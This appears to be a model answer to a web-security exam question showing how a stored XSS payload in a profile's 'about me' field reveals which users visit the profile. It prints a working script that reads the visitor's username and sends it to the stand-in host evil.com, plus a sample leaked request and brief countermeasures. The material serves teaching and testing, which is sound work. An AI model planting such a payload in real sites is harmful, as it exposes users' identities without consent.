# Answer A: Privacy Violation (2 points)

**Goal:**  Show how Eve can discover the usernames of users who visit her profile, despite the platform’s claim that a user cannot know who visited his profile.

---

## 1. Threat model and assumptions

1. **XSS vector** – Eve can store arbitrary HTML/JavaScript in the *about‑me* field of her own profile. The platform renders this content **without sanitisation**, so the injected script runs in the **same origin (https://friendly.com)** as the rest of the page.
2. **Username visibility** – After a user logs in, the page displays the logged‑in username in a visible DOM element (e.g., `<span id="username">alice</span>`). The element is part of the page that is loaded when a visitor looks at Eve’s profile.
3. **Same‑origin policy** – Because the malicious script executes under the `friendly.com` origin, it can freely read any DOM element on the page, including the element that shows the logged‑in username.
4. **Network egress** – The attacker controls a server (e.g., `https://evil.com`) that can receive HTTP requests from the victim’s browser. The browser will automatically send a GET request for any URL placed in an `<img>`, `<script>`, `<iframe>`, or by using `fetch`/`XMLHttpRequest` (the latter may be blocked by CORS, but a simple GET to an image URL is not).

---

## 2. Exploit construction

Eve crafts a payload that performs the following steps when a logged‑in user visits her profile:

1. **Locate the username element** – Using standard DOM APIs (`document.querySelector`, `getElementById`, etc.) the script extracts the displayed username.
2. **Encode the username** – The value is URL‑encoded so that it can safely be placed inside a query string.
3. **Exfiltrate the username** – The script creates an `<img>` element whose `src` attribute points to Eve’s server and includes the extracted username as a query‑parameter. The browser fetches the image, thereby sending the username to the attacker’s server.

A concrete HTML snippet that accomplishes this is shown below:

```html
<!-- Eve’s malicious "about me" content -->
<script>
  (function(){
    // 1. Find the element that contains the logged‑in user's name.
    var nameEl = document.querySelector('#username')
               || document.querySelector('.user-name')
               || document.querySelector('[data‑username]');
    if (!nameEl) return; // fail silently if the layout changes

    // 2. Extract the displayed username.
    var username = nameEl.textContent.trim();
    if (!username) return;

    // 3. Encode the value for safe transmission.
    var enc = encodeURIComponent(username);

    // 4. Create an image request that leaks the username.
    var img = new Image();
    img.src = 'https://evil.com/collect?user=' + enc;
    // The image is never added to the DOM; the request fires immediately.
  })();
</script>
```

### Why this works
* The script runs **in the victim’s browser** under the same origin as the rest of the page, so it can read the DOM without restriction.
* An `<img>` request is **cross‑origin safe** – the browser does not enforce CORS for simple GETs of image resources, so the request reaches `evil.com` and carries the username in the URL.
* No user interaction is required; merely viewing the profile triggers the payload.

---

## 3. Resulting privacy breach

Every time a logged‑in user (e.g., *alice*, *bob*, *carol*) visits Eve’s profile, the attacker’s server receives a request such as:
```
GET /collect?user=alice HTTP/1.1
Host: evil.com
User-Agent: …
```
By logging these requests, Eve builds a complete list of usernames that have traversed her profile page – an unequivocal violation of the advertised privacy guarantee.

---

## 4. Counter‑measures (brief, for completeness)

* **Output sanitisation** – Escape or strip `<script>` tags and any JavaScript‑capable attributes (e.g., `onload`, `onclick`).
* **Content Security Policy (CSP)** – Enforce a restrictive CSP that disallows inline scripts (`script-src 'self'`) and the loading of external resources from untrusted domains.
* **HttpOnly cookies** – While not directly preventing the described DOM read, HttpOnly reduces the attack surface for session‑stealing XSS.
* **Separate display of usernames** – Render the username via server‑side templating that does not appear in the DOM (e.g., embed it in an image rendered on the server) or hide it behind a shadow‑DOM that is not accessible to page scripts.

---

**Conclusion:** By exploiting the stored XSS vulnerability in the *about‑me* field, Eve can inject a script that reads the logged‑in username from the page’s DOM and exfiltrates it to a server she controls. This allows her to discover precisely which users have visited her profile, thereby breaching the system’s privacy guarantee.
